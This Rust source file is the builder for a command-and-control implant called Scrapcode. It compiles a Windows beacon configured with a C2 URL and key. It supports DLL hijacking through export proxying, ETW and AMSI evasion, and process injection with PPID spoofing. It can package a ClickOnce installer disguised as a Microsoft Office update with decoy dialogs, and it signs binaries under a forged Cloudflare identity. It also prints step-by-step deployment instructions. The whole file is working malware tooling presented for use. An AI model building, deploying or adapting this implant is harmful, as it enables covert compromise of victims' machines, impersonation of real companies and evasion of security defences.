//! Scrapcode payload builder — one command to compile a configured implant.
//!
//! Usage:
//!   builder --url https://c2.example.com --key <64-hex> --profile azure-cdn
//!
//! This sets all compile-time env vars and cross-compiles the implant
//! for Windows x86_64 in release mode. Optionally signs the binary with
//! a self-signed Authenticode certificate via osslsigncode.

use clap::Parser;
use shared::crypto::CryptoCtx;
use shared::profile::MalleableProfile;
use std::process::Command;

mod pe;
mod srdi;
mod codegen;
mod clickonce;

#[derive(Parser)]
#[command(name = "scrapcode-builder", about = "Compile a configured Scrapcode implant")]
struct Args {
    /// C2 server base URL (e.g., https://c2.example.com:443).
    /// If omitted, the builder runs in interactive mode.
    #[arg(long)]
    url: Option<String>,

    /// Pre-shared key as 64-char hex. If omitted, generates one.
    #[arg(long)]
    key: Option<String>,

    /// Malleable profile name or path to JSON file
    #[arg(long, default_value = "default")]
    profile: String,

    /// User-Agent string
    #[arg(long, default_value = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")]
    ua: String,

    /// Beacon sleep interval in seconds
    #[arg(long, default_value = "10")]
    sleep: u64,

    /// Jitter (0.0 - 1.0)
    #[arg(long, default_value = "0.2")]
    jitter: f64,

    /// Kill date as Unix timestamp (0 = no kill date)
    #[arg(long, default_value = "0")]
    kill_date: u64,

    /// Registration token for server auth
    #[arg(long)]
    reg_token: Option<String>,

    /// Output format: exe or dll
    #[arg(long, default_value = "dll")]
    format: String,

    /// Path to original DLL for export proxying (DLL hijacking)
    /// The built DLL will forward all exports to <name>_orig.dll
    #[arg(long)]
    proxy_dll: Option<String>,

    /// Spawnto method: none (in-process), inject (spawn-and-inject)
    #[arg(long, default_value = "none")]
    spawnto: String,

    /// Disable ETW/AMSI evasion patches
    #[arg(long)]
    no_evasion: bool,

    /// Target triple (default: x86_64-pc-windows-gnu)
    #[arg(long, default_value = "x86_64-pc-windows-gnu")]
    target: String,

    /// Output path for the compiled implant
    #[arg(long, short)]
    output: Option<String>,

    /// Sign the binary with a self-signed Authenticode certificate
    #[arg(long)]
    sign: bool,

    /// Use an existing PFX/P12 certificate file instead of generating one
    #[arg(long)]
    sign_pfx: Option<String>,

    /// Timestamp URL for Authenticode countersigning
    #[arg(long)]
    sign_timestamp: Option<String>,

    /// Decoy type for ClickOnce: none, error, installer, pdf
    #[arg(long, default_value = "error")]
    decoy: String,

    /// Custom decoy message for error/installer decoy types
    #[arg(long)]
    decoy_message: Option<String>,

    /// Path to a PDF file for --decoy pdf
    #[arg(long)]
    decoy_pdf: Option<String>,

    /// ClickOnce application name (shown to user during install)
    #[arg(long, default_value = "Microsoft Office Update")]
    clickonce_name: String,

    /// ClickOnce publisher name
    #[arg(long, default_value = "Microsoft Corporation")]
    clickonce_publisher: String,

    /// URL where the encrypted payload will be hosted (for staged delivery).
    /// The builder outputs the encrypted payload file; you host it at this URL.
    #[arg(long)]
    stage_url: Option<String>,
}

fn prompt(label: &str) -> String {
    use std::io::Write;
    eprint!("  {label}");
    std::io::stderr().flush().ok();
    let mut buf = String::new();
    std::io::stdin().read_line(&mut buf).unwrap_or_default();
    buf.trim().to_string()
}

fn prompt_default(label: &str, default: &str) -> String {
    let input = prompt(&format!("{label} [{default}]: "));
    if input.is_empty() { default.to_string() } else { input }
}

fn prompt_choice(label: &str, options: &[(&str, &str)], default: usize) -> String {
    eprintln!("\n  {label}");
    for (i, (key, desc)) in options.iter().enumerate() {
        let marker = if i == default { " (default)" } else { "" };
        eprintln!("    {}. {key} — {desc}{marker}", i + 1);
    }
    let input = prompt("> ");
    if input.is_empty() {
        return options[default].0.to_string();
    }
    if let Ok(n) = input.parse::<usize>() {
        if n >= 1 && n <= options.len() {
            return options[n - 1].0.to_string();
        }
    }
    for (key, _) in options {
        if input.eq_ignore_ascii_case(key) {
            return key.to_string();
        }
    }
    options[default].0.to_string()
}

fn interactive(args: &mut Args) {
    println!("\n  SCRAPCODE BUILDER — Interactive\n  ────────────────────────────────\n");

    if args.url.is_none() {
        let u = prompt("C2 URL (e.g., https://c2.example.com:443): ");
        if u.is_empty() {
            eprintln!("  [!] URL is required");
            std::process::exit(1);
        }
        args.url = Some(u);
    }

    if args.key.is_none() {
        let k = prompt("PSK (64-hex, Enter to auto-generate): ");
        if !k.is_empty() {
            args.key = Some(k);
        }
    }

    args.format = prompt_choice(
        "Output format:",
        &[
            ("dll", "DLL for hijacking"),
            ("exe", "Standalone EXE"),
            ("clickonce", "ClickOnce deployment package"),
        ],
        0,
    );

    if args.format.eq_ignore_ascii_case("clickonce") {
        args.decoy = prompt_choice(
            "Decoy type:",
            &[
                ("error", "Fake error dialog"),
                ("installer", "Fake progress bar"),
                ("pdf", "Open a decoy PDF document"),
                ("none", "Silent (no UI)"),
            ],
            0,
        );
        if args.decoy == "pdf" && args.decoy_pdf.is_none() {
            let p = prompt("Path to decoy PDF (Enter for default): ");
            if !p.is_empty() {
                args.decoy_pdf = Some(p);
            }
        }
        args.clickonce_name = prompt_default("Application name", &args.clickonce_name);
        args.clickonce_publisher = prompt_default("Publisher name", &args.clickonce_publisher);
        if args.stage_url.is_none() {
            let u = prompt("Staging URL for encrypted payload: ");
            if !u.is_empty() {
                args.stage_url = Some(u);
            }
        }
    }

    if args.format.eq_ignore_ascii_case("dll") && args.proxy_dll.is_none() {
        let p = prompt("Proxy DLL path (original DLL for export forwarding, Enter to skip): ");
        if !p.is_empty() {
            args.proxy_dll = Some(p);
        }
    }

    args.spawnto = prompt_choice(
        "Beacon execution mode:",
        &[
            ("none", "In-process (runs inside hijacked app)"),
            ("inject", "Spawn-and-inject with EP stomp + PPID spoof + section mapping"),
        ],
        0,
    );

    let evasion = prompt_choice(
        "Evasion patches (ETW + AMSI):",
        &[("on", "Patch ETW and AMSI at runtime"), ("off", "No evasion (lab/testing)")],
        0,
    );
    args.no_evasion = evasion == "off";

    args.profile = prompt_default(
        "Malleable profile",
        &args.profile,
    );

    let sleep_str = prompt_default("Sleep interval (seconds)", &args.sleep.to_string());
    args.sleep = sleep_str.parse().unwrap_or(10);

    let jitter_str = prompt_default("Jitter (0.0–1.0)", &args.jitter.to_string());
    args.jitter = jitter_str.parse().unwrap_or(0.2);

    let sign_input = prompt_choice(
        "Code signing:",
        &[("no", "Don't sign"), ("self", "Self-signed Authenticode"), ("pfx", "Existing PFX certificate")],
        0,
    );
    match sign_input.as_str() {
        "self" => {
            args.sign = true;
        }
        "pfx" => {
            args.sign = true;
            let pfx = prompt("PFX file path: ");
            args.sign_pfx = Some(pfx);
        }
        _ => {}
    }

    println!();
}

fn main() {
    let mut args = Args::parse();

    // Interactive mode when no URL provided on CLI
    if args.url.is_none() {
        interactive(&mut args);
    }

    let url = match args.url {
        Some(ref u) => u.clone(),
        None => {
            eprintln!("  [!] --url is required");
            std::process::exit(1);
        }
    };

    println!("\n  SCRAPCODE BUILDER\n  ─────────────────\n");

    // Validate format
    let is_clickonce = args.format.eq_ignore_ascii_case("clickonce");
    match args.format.to_lowercase().as_str() {
        "exe" | "dll" | "clickonce" => {}
        other => {
            eprintln!("  [!] Invalid --format: {other}");
            eprintln!("  Options: exe, dll, clickonce");
            std::process::exit(1);
        }
    }

    if is_clickonce {
        // ClickOnce forces DLL build + inject spawnto
        if args.spawnto == "none" {
            args.spawnto = "inject".to_string();
        }
        if args.proxy_dll.is_some() {
            eprintln!("  [!] --proxy-dll is incompatible with --format clickonce");
            std::process::exit(1);
        }
        match args.decoy.as_str() {
            "none" | "error" | "installer" | "pdf" => {}
            other => {
                eprintln!("  [!] Invalid --decoy: {other}");
                eprintln!("  Options: none, error, installer, pdf");
                std::process::exit(1);
            }
        }
    }

    // Validate spawnto
    match args.spawnto.as_str() {
        "none" | "inject" => {}
        other => {
            eprintln!("  [!] Invalid --spawnto: {other}");
            eprintln!("  Options: none, inject");
            std::process::exit(1);
        }
    }

    // Resolve profile to a concrete struct — only this one gets baked into the implant
    let (resolved_profile, profile_display) = if let Some(p) = MalleableProfile::by_name(&args.profile) {
        let display = format!("{} (built-in)", args.profile);
        (p, display)
    } else if std::path::Path::new(&args.profile).exists() {
        match MalleableProfile::from_file(&args.profile) {
            Ok(p) => {
                let display = format!("{} (from {})", p.name, args.profile);
                (p, display)
            }
            Err(e) => {
                eprintln!("  [!] Bad profile file: {e}");
                std::process::exit(1);
            }
        }
    } else {
        eprintln!("  [!] Unknown profile: {}", args.profile);
        eprintln!("  Available: {}", MalleableProfile::list_profiles().join(", "));
        std::process::exit(1);
    };
    let profile_json = serde_json::to_string(&resolved_profile).expect("profile serialization failed");

    // Generate or validate PSK
    let key_hex = match args.key {
        Some(k) => {
            if k.len() != 64 || hex::decode(&k).is_err() {
                eprintln!("  [!] Key must be 64 hex characters");
                std::process::exit(1);
            }
            k
        }
        None => {
            let (_key, hex) = CryptoCtx::generate_key();
            println!("  [+] Generated PSK: {hex}");
            hex
        }
    };

    println!("  URL:       {url}");
    let format_display = if is_clickonce { "ClickOnce".to_string() } else { args.format.to_uppercase() };
    println!("  Format:    {format_display}");
    println!("  Profile:   {profile_display}");
    println!("  Sleep:     {}s ±{:.0}%", args.sleep, args.jitter * 100.0);
    println!("  Target:    {}", args.target);
    println!("  Evasion:   {}", if args.no_evasion { "off" } else { "on" });
    if is_clickonce {
        println!("  Decoy:     {}", args.decoy);
        println!("  App name:  {}", args.clickonce_name);
        println!("  Publisher: {}", args.clickonce_publisher);
    }
    println!("  Spawnto:   {}", match args.spawnto.as_str() {
        "none" => "in-process",
        "inject" => "spawn-and-inject (EP stomp + PPID spoof + section mapping)",
        s => s,
    });
    if args.kill_date > 0 {
        println!("  Kill date: {}", args.kill_date);
    }
    if args.reg_token.is_some() {
        println!("  Reg token: (set)");
    }
    println!();

    let build_dll = args.format.eq_ignore_ascii_case("dll") || is_clickonce;

    // Handle DLL proxy generation
    let proxy_def_path = if build_dll {
        if let Some(ref proxy_path) = args.proxy_dll {
            match generate_proxy_def(proxy_path) {
                Ok(info) => {
                    println!("  [+] Parsed {} exports from {}", info.export_count, info.dll_name);
                    println!("  [+] Forwards to: {}", info.orig_name);
                    println!("  [+] Def file: {}", info.def_path);
                    Some(info)
                }
                Err(e) => {
                    eprintln!("  [!] Failed to parse proxy DLL: {e}");
                    std::process::exit(1);
                }
            }
        } else {
            None
        }
    } else {
        None
    };

    // Build cargo features
    let mut features = Vec::new();
    if args.no_evasion {
        features.push("noevasion");
    }
    if args.spawnto != "none" {
        features.push("spawnto");
    }

    let mut cmd = Command::new("cargo");

    let cwd = std::env::current_dir().unwrap_or_default();
    let remap = format!(
        "{}=. --remap-path-prefix {}=dep",
        cwd.display(),
        home_cargo_registry()
    );
    cmd.arg("build")
        .arg("--release")
        .arg("--target")
        .arg(&args.target)
        .arg("-p")
        .arg("svcutil");

    if !features.is_empty() {
        cmd.arg("--features").arg(features.join(","));
    }

    if build_dll {
        cmd.arg("--lib");
    } else {
        cmd.arg("--bin").arg("svcutil");
    }

    cmd.env("RUSTFLAGS", format!("--remap-path-prefix {remap}"))
        .env("C2_URL", &url)
        .env("C2_KEY", &key_hex)
        .env("C2_PROFILE_DATA", &profile_json)
        .env("C2_UA", &args.ua)
        .env("C2_SLEEP", args.sleep.to_string())
        .env("C2_JITTER", args.jitter.to_string())
        .env("C2_KILL_DATE", args.kill_date.to_string())
        .env("SCRAPCODE_XOR_KEY_2024", "SCRAPCODE_XOR_KEY_2024");

    if args.spawnto != "none" {
        cmd.env("SPAWNTO_TARGET", &args.spawnto);
    }

    if let Some(ref token) = args.reg_token {
        cmd.env("C2_REG_TOKEN", token);
    }

    // Tell build.rs where the .def file is for proxy DLL linking
    if let Some(ref info) = proxy_def_path {
        cmd.env("SCRAPCODE_PROXY_DEF", &info.def_path);
    }

    println!("  [*] Compiling implant ({}{})...\n",
        if build_dll { "DLL" } else { "EXE" },
        if features.is_empty() { String::new() } else { format!(", features: {}", features.join("+")) },
    );

    let status = cmd.status();

    match status {
        Ok(s) if s.success() => {
            let ext = if build_dll { ".dll" } else if args.target.contains("windows") { ".exe" } else { "" };
            let artifact = format!(
                "target/{}/release/svcutil{}",
                args.target,
                ext
            );

            // For proxy DLL, rename output to match the target DLL name
            let final_artifact = if let Some(ref info) = proxy_def_path {
                let renamed = format!("target/{}/release/{}", args.target, info.dll_name);
                if let Err(e) = std::fs::copy(&artifact, &renamed) {
                    eprintln!("  [!] Failed to rename to {}: {e}", info.dll_name);
                    artifact
                } else {
                    println!("  [+] Renamed to: {}", info.dll_name);
                    renamed
                }
            } else {
                artifact
            };

            // ── ClickOnce packaging pipeline (SMB delivery) ─────
            if is_clickonce {
                println!("  [*] Starting ClickOnce packaging pipeline...\n");

                let stage_url = match args.stage_url {
                    Some(ref u) => u.clone(),
                    None => {
                        eprintln!("  [!] --stage-url is required for ClickOnce format");
                        eprintln!("  [!] UNC path to DLL on SMB share (no disk write on target).");
                        eprintln!("  [!] Example: --stage-url \\\\\\\\10.0.0.1\\\\share\\\\svcutil.dll");
                        std::process::exit(1);
                    }
                };

                let dll_bytes = match std::fs::read(&final_artifact) {
                    Ok(b) => b,
                    Err(e) => {
                        eprintln!("  [!] Can't read DLL: {e}");
                        std::process::exit(1);
                    }
                };
                println!("  [+] DLL size: {} bytes", dll_bytes.len());

                let output_dir = args.output.as_deref().unwrap_or("clickonce_output");
                let _ = std::fs::create_dir_all(output_dir);

                // Copy raw DLL to output dir (user places this on the SMB share)
                let dll_out = format!("{}/svcutil.dll", output_dir);
                std::fs::write(&dll_out, &dll_bytes).unwrap_or_else(|e| {
                    eprintln!("  [!] Can't write DLL: {e}");
                    std::process::exit(1);
                });
                println!("  [+] Implant DLL: {dll_out}");

                let xor_key = codegen::generate_key();
                let csharp_source = codegen::generate_staged_loader(
                    &stage_url,
                    &xor_key,
                    &args.decoy,
                    args.decoy_message.as_deref(),
                );

                let cs_path = format!("{}/Loader.cs", output_dir);
                std::fs::write(&cs_path, &csharp_source).unwrap_or_else(|e| {
                    eprintln!("  [!] Can't write C# source: {e}");
                    std::process::exit(1);
                });
                println!("  [+] Loader source: {cs_path} ({} bytes)", csharp_source.len());

                let safe_name = args.clickonce_name.replace(' ', ".");
                let exe_path = format!("{}/{}.exe", output_dir, safe_name);

                let csc_path = r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe";
                if std::path::Path::new(csc_path).exists() {
                    println!("  [*] Compiling with csc.exe...");
                    let result = Command::new(csc_path)
                        .args(&[
                            "/unsafe", "/target:winexe", "/platform:x64",
                            "/optimize+", "/nologo",
                            &format!("/out:{}", exe_path),
                            &cs_path,
                        ])
                        .output();
                    match result {
                        Ok(out) if out.status.success() => {
                            println!("  [+] Compiled: {exe_path}");
                            if let Ok(meta) = std::fs::metadata(&exe_path) {
                                println!("  [*] Size: {:.1} KB", meta.len() as f64 / 1024.0);
                            }
                        }
                        Ok(out) => {
                            eprintln!("  [!] Compilation failed:");
                            eprintln!("{}", String::from_utf8_lossy(&out.stderr));
                        }
                        Err(e) => eprintln!("  [!] Can't run compiler: {e}"),
                    }
                } else {
                    println!("\n  [*] No C# compiler found. Compile on Windows:");
                    println!("    csc.exe /unsafe /target:winexe /platform:x64 /optimize+ /out:{safe_name}.exe Loader.cs");
                }

                if args.sign && std::path::Path::new(&exe_path).exists() {
                    sign_binary(
                        &exe_path,
                        args.sign_pfx.as_deref(),
                        args.sign_timestamp.as_deref(),
                    );
                }

                if std::path::Path::new(&exe_path).exists() {
                    let exe_bytes = std::fs::read(&exe_path).unwrap();
                    let co_config = clickonce::ClickOnceConfig {
                        app_name: args.clickonce_name.clone(),
                        publisher: args.clickonce_publisher.clone(),
                        version: "1.0.0.0".to_string(),
                    };
                    match clickonce::package_clickonce(output_dir, &co_config, &exe_bytes) {
                        Ok(()) => {
                            println!("  [+] ClickOnce package generated");
                            println!("  [+] Deployment manifest: {output_dir}/{safe_name}.application");
                        }
                        Err(e) => eprintln!("  [!] ClickOnce packaging failed: {e}"),
                    }
                }

                println!("\n  ── Deployment ─────────────────────────────────────");
                println!("  1. Place svcutil.dll on the SMB share at: {stage_url}");
                if !std::path::Path::new(&exe_path).exists() {
                    println!("  2. Compile Loader.cs on Windows:");
                    println!("     csc.exe /unsafe /target:winexe /platform:x64 /optimize+ /out:{safe_name}.exe Loader.cs");
                } else {
                    println!("  2. Host the entire {output_dir}/ directory on a web server");
                    println!("  3. Target URL: https://your-server/{safe_name}.application");
                }
            } else {
            // ── Standard DLL/EXE output ──────────────────────────

            // Copy to output path if specified
            if let Some(ref out) = args.output {
                match std::fs::copy(&final_artifact, out) {
                    Ok(_) => println!("\n  [+] Implant written to: {out}"),
                    Err(e) => {
                        eprintln!("\n  [!] Failed to copy: {e}");
                        println!("  [+] Artifact at: {final_artifact}");
                    }
                }
            } else {
                println!("\n  [+] Implant at: {final_artifact}");
            }

            let final_path = args.output.as_deref().unwrap_or(&final_artifact);

            // Authenticode signing
            if args.sign {
                sign_binary(
                    final_path,
                    args.sign_pfx.as_deref(),
                    args.sign_timestamp.as_deref(),
                );
            }

            // Print file size
            if let Ok(meta) = std::fs::metadata(final_path) {
                let size_mb = meta.len() as f64 / 1024.0 / 1024.0;
                println!("  [*] Size: {size_mb:.1} MB");
            }

            if let Some(ref info) = proxy_def_path {
                println!("\n  DLL Hijack deployment:");
                println!("    1. Rename original {} → {}", info.dll_name, info.orig_name);
                println!("    2. Drop built DLL as {}", info.dll_name);
                println!("    3. Both files go next to the target .exe");
            }

            match args.spawnto.as_str() {
                "none" => println!("\n  Beacon mode: in-process (lives inside hijacked app)"),
                "inject" => {
                    println!("\n  Beacon mode: spawnto → spawn-and-inject");
                    println!("    PPID-spoofed dllhost.exe (under svchost.exe DcomLaunch).");
                    println!("    EP stomp + section mapping (MEM_MAPPED RX) + LoadLibraryW.");
                    println!("    Falls back to inject-into-existing if CreateProcess is blocked.");
                }
                _ => {}
            }

            } // end else (non-clickonce)
        }
        Ok(s) => {
            eprintln!("\n  [!] Build failed with exit code: {s}");
            std::process::exit(1);
        }
        Err(e) => {
            eprintln!("\n  [!] Failed to run cargo: {e}");
            std::process::exit(1);
        }
    }
}

fn sign_binary(
    pe_path: &str,
    pfx_path: Option<&str>,
    timestamp_url: Option<&str>,
) {
    const CN: &str = "Cloudflare Systems Inc";
    const SUBJECT: &str = "/CN=Cloudflare Systems Inc/O=Cloudflare Systems Inc/L=San Francisco/ST=California/C=US";

    if Command::new("osslsigncode").arg("--version").output().is_err() {
        eprintln!("  [!] osslsigncode not found — run setup.sh or install manually");
        eprintln!("  [!] Skipping code signing");
        return;
    }

    if let Some(pfx) = pfx_path {
        println!("  [*] Signing with PFX: {pfx}");

        let pass = prompt("  PFX password (Enter for none): ");

        let mut cmd = Command::new("osslsigncode");
        cmd.arg("sign")
            .arg("-pkcs12").arg(pfx)
            .arg("-pass").arg(&pass)
            .arg("-h").arg("sha256")
            .arg("-n").arg(CN);

        if let Some(ts) = timestamp_url {
            cmd.arg("-ts").arg(ts);
        }

        cmd.arg("-in").arg(pe_path)
            .arg("-out").arg(format!("{pe_path}.signed"));

        match cmd.output() {
            Ok(out) if out.status.success() => {
                let _ = std::fs::rename(format!("{pe_path}.signed"), pe_path);
                println!("  [+] Signed with PFX certificate");
            }
            Ok(out) => {
                eprintln!("  [!] Signing failed: {}", String::from_utf8_lossy(&out.stderr));
            }
            Err(e) => eprintln!("  [!] Failed to run osslsigncode: {e}"),
        }
        return;
    }

    println!("  [*] Generating self-signed certificate...");

    let tmp = std::env::temp_dir();
    let cert_pem = tmp.join("scrapcode_sign_cert.pem");
    let key_pem = tmp.join("scrapcode_sign_key.pem");

    let gen = Command::new("openssl")
        .args([
            "req", "-x509", "-newkey", "rsa:2048",
            "-keyout", key_pem.to_str().unwrap(),
            "-out", cert_pem.to_str().unwrap(),
            "-days", "365", "-nodes",
            "-subj", SUBJECT,
            "-addext", "extendedKeyUsage=codeSigning",
            "-addext", "basicConstraints=CA:FALSE",
        ])
        .output();

    match gen {
        Ok(out) if out.status.success() => {}
        Ok(out) => {
            eprintln!("  [!] Certificate generation failed: {}", String::from_utf8_lossy(&out.stderr));
            return;
        }
        Err(e) => {
            eprintln!("  [!] Failed to run openssl: {e}");
            return;
        }
    }

    println!("  [*] Signing binary as \"{CN}\"...");

    let mut cmd = Command::new("osslsigncode");
    cmd.arg("sign")
        .arg("-certs").arg(cert_pem.to_str().unwrap())
        .arg("-key").arg(key_pem.to_str().unwrap())
        .arg("-h").arg("sha256")
        .arg("-n").arg(CN);

    if let Some(ts) = timestamp_url {
        cmd.arg("-ts").arg(ts);
    }

    cmd.arg("-in").arg(pe_path)
        .arg("-out").arg(format!("{pe_path}.signed"));

    match cmd.output() {
        Ok(out) if out.status.success() => {
            let _ = std::fs::rename(format!("{pe_path}.signed"), pe_path);
            println!("  [+] Binary signed (self-signed Authenticode)");
        }
        Ok(out) => {
            eprintln!("  [!] Signing failed: {}", String::from_utf8_lossy(&out.stderr));
        }
        Err(e) => eprintln!("  [!] Failed to run osslsigncode: {e}"),
    }

    let _ = std::fs::remove_file(&cert_pem);
    let _ = std::fs::remove_file(&key_pem);
}

fn home_cargo_registry() -> String {
    if let Ok(home) = std::env::var("CARGO_HOME") {
        return format!("{home}/registry/src");
    }
    if let Ok(home) = std::env::var("HOME") {
        return format!("{home}/.cargo/registry/src");
    }
    "/root/.cargo/registry/src".into()
}

mod hex {
    pub fn decode(s: &str) -> Result<Vec<u8>, ()> {
        if s.len() % 2 != 0 { return Err(()); }
        (0..s.len())
            .step_by(2)
            .map(|i| u8::from_str_radix(&s[i..i+2], 16).map_err(|_| ()))
            .collect()
    }
}

// ── PE export table parser for DLL proxying ─────────────────────────

struct ProxyInfo {
    dll_name: String,
    orig_name: String,
    def_path: String,
    export_count: usize,
}

fn generate_proxy_def(dll_path: &str) -> Result<ProxyInfo, String> {
    let data = std::fs::read(dll_path)
        .map_err(|e| format!("can't read {dll_path}: {e}"))?;

    let exports = parse_pe_exports(&data)?;
    if exports.is_empty() {
        return Err("no exports found in DLL".into());
    }

    let dll_filename = std::path::Path::new(dll_path)
        .file_name()
        .and_then(|n| n.to_str())
        .ok_or("bad DLL path")?
        .to_string();

    let stem = std::path::Path::new(&dll_filename)
        .file_stem()
        .and_then(|n| n.to_str())
        .unwrap_or("proxy");

    let orig_name = format!("{stem}_orig.dll");

    // Write .def file into the implant directory so build.rs can find it
    let def_path = format!("implant/proxy_exports.def");
    let abs_def_path = std::env::current_dir()
        .unwrap_or_default()
        .join(&def_path);

    let mut def = String::new();
    def.push_str("EXPORTS\n");
    for export in &exports {
        // Forwarded export: our DLL re-exports to the renamed original
        def.push_str(&format!("    {} = {}.{}\n", export, orig_name.trim_end_matches(".dll"), export));
    }

    std::fs::write(&abs_def_path, &def)
        .map_err(|e| format!("can't write def file: {e}"))?;

    Ok(ProxyInfo {
        dll_name: dll_filename,
        orig_name,
        def_path: abs_def_path.to_string_lossy().to_string(),
        export_count: exports.len(),
    })
}

fn parse_pe_exports(data: &[u8]) -> Result<Vec<String>, String> {
    let pe_info = pe::parse_pe(data)?;

    let (export_rva, _export_size) = pe::data_directory(data, &pe_info, 0)
        .ok_or("no export directory")?;

    let export_file_offset = pe::rva_to_offset(export_rva, &pe_info.sections)
        .ok_or("can't resolve export directory RVA")?;

    let ed = export_file_offset;
    if ed + 40 > data.len() {
        return Err("export directory truncated".into());
    }

    let num_names = u32::from_le_bytes([data[ed+24], data[ed+25], data[ed+26], data[ed+27]]) as usize;
    let names_rva = u32::from_le_bytes([data[ed+32], data[ed+33], data[ed+34], data[ed+35]]) as usize;
    let num_functions = u32::from_le_bytes([data[ed+20], data[ed+21], data[ed+22], data[ed+23]]) as usize;
    let functions_rva = u32::from_le_bytes([data[ed+28], data[ed+29], data[ed+30], data[ed+31]]) as usize;
    let ordinals_rva = u32::from_le_bytes([data[ed+36], data[ed+37], data[ed+38], data[ed+39]]) as usize;
    let ordinal_base = u32::from_le_bytes([data[ed+16], data[ed+17], data[ed+18], data[ed+19]]) as usize;

    let names_offset = pe::rva_to_offset(names_rva, &pe_info.sections).ok_or("can't resolve names RVA")?;
    let functions_offset = pe::rva_to_offset(functions_rva, &pe_info.sections).ok_or("can't resolve functions RVA")?;
    let ordinals_offset = pe::rva_to_offset(ordinals_rva, &pe_info.sections).ok_or("can't resolve ordinals RVA")?;

    let mut exports = Vec::new();
    let mut named_ordinals = std::collections::HashSet::new();

    for i in 0..num_names {
        let name_rva_off = names_offset + i * 4;
        if name_rva_off + 4 > data.len() { break; }
        let name_rva = u32::from_le_bytes([
            data[name_rva_off], data[name_rva_off+1], data[name_rva_off+2], data[name_rva_off+3]
        ]) as usize;

        let name_off = match pe::rva_to_offset(name_rva, &pe_info.sections) {
            Some(o) => o,
            None => continue,
        };

        let name = pe::read_cstring(data, name_off);
        if !name.is_empty() {
            let ord_off = ordinals_offset + i * 2;
            if ord_off + 2 <= data.len() {
                let ord_idx = u16::from_le_bytes([data[ord_off], data[ord_off+1]]) as usize;
                named_ordinals.insert(ord_idx);
            }
            exports.push(name);
        }
    }

    for i in 0..num_functions {
        if named_ordinals.contains(&i) {
            continue;
        }
        let func_rva_off = functions_offset + i * 4;
        if func_rva_off + 4 > data.len() { break; }
        let func_rva = u32::from_le_bytes([
            data[func_rva_off], data[func_rva_off+1], data[func_rva_off+2], data[func_rva_off+3]
        ]) as usize;
        if func_rva != 0 {
            let ordinal = ordinal_base + i;
            exports.push(format!("ord{} @{} NONAME", ordinal, ordinal));
        }
    }

    Ok(exports)
}
